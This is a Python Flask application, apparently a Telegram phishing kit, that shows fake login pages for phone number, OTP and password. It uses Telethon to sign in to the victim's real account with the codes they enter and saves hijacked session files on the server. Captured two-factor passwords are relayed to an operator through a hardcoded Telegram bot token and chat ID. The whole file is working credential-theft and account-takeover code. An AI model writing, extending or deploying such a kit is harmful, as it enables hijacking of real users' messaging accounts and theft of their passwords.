import os, json, threading, asyncio, requests
from flask import Flask, render_template, request, redirect, url_for, session, flash, jsonify
from telethon import TelegramClient
from telethon.errors import SessionPasswordNeededError

app = Flask(__name__)
app.secret_key = "supersecret"

API_ID = 34946540
API_HASH = "7554a5e9dd52df527bfc39d8511413fd"

BOT_TOKEN = "8290008765:AAE1995YG-pTn2WRKAMP7gzZx04AP71gWes"
CHAT_ID = "7428919634"

SESSION_DIR = "sessions"
os.makedirs(SESSION_DIR, exist_ok=True)

LAST = {}

def norm(p): return p.replace(".session","").replace(".pending","")

def save(phone, otp=None, password=None):
    phone = norm(phone)
    LAST.setdefault(phone, {"otp":None,"password":None})
    if otp: LAST[phone]["otp"] = otp
    if password: LAST[phone]["password"] = password

def get(phone):
    return LAST.get(norm(phone), {"otp":None,"password":None})

# ---------- GLOBAL EVENT LOOP ----------
loop = asyncio.new_event_loop()
threading.Thread(target=lambda:(asyncio.set_event_loop(loop),loop.run_forever()),daemon=True).start()

def run(coro):
    return asyncio.run_coroutine_threadsafe(coro, loop).result()

# ---------- TELETHON CORE ----------
async def send_code(phone):
    path = os.path.join(SESSION_DIR, phone+".pending")
    client = TelegramClient(path, API_ID, API_HASH)
    await client.connect()
    sent = await client.send_code_request(phone)
    await client.disconnect()
    return sent.phone_code_hash

async def do_login(phone, code, h):
    path = os.path.join(SESSION_DIR, phone+".pending")
    client = TelegramClient(path, API_ID, API_HASH)
    await client.connect()
    try:
        await client.sign_in(phone, code, h)
        await client.disconnect()
        os.rename(path+".session", os.path.join(SESSION_DIR, phone+".session"))
        return "ok"
    except SessionPasswordNeededError:
        await client.disconnect()
        return "pwd"
    except:
        await client.disconnect()
        return "bad"

async def do_password(phone, pwd):
    path = os.path.join(SESSION_DIR, phone+".pending")
    client = TelegramClient(path, API_ID, API_HASH)
    await client.connect()
    try:
        await client.sign_in(password=pwd)
        await client.disconnect()
        os.rename(path+".session", os.path.join(SESSION_DIR, phone+".session"))
        return True
    except:
        await client.disconnect()
        return False

# ---------- BOT ----------
@app.route("/bot", methods=["POST"])
def bot():
    d = request.get_json()
    q = d["callback_query"]
    phone = q["data"].replace("cek_","")
    cid = q["message"]["chat"]["id"]
    info = get(phone)

    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", data={
        "chat_id": cid,
        "text": f"OTP: {info['otp'] or '-'}\nPassword: {info['password'] or '-'}"
    })
    return jsonify(ok=True)

# ---------- ROUTES ----------
@app.route("/", methods=["GET","POST"])
def login():
    if request.method=="POST":
        phone = request.form["phone"]
        session["phone"] = phone
        session["hash"] = run(send_code(phone))
        return redirect("/otp")
    return render_template("login.html")

@app.route("/otp", methods=["GET","POST"])
def otp():
    phone = session["phone"]
    if request.method=="POST":
        r = run(do_login(phone, request.form["otp"], session["hash"]))
        if r=="ok": return redirect("/success")
        if r=="pwd": return redirect("/password")
        flash("OTP salah")
    return render_template("otp.html")

@app.route("/password", methods=["GET","POST"])
def password():
    phone = session["phone"]
    if request.method=="POST":
        if run(do_password(phone, request.form["password"])):
            save(phone, password=request.form["password"])
            return redirect("/success")
        flash("Password salah")
    return render_template("password.html")

@app.route("/success")
def success():
    return render_template("success.html", phone=session["phone"])
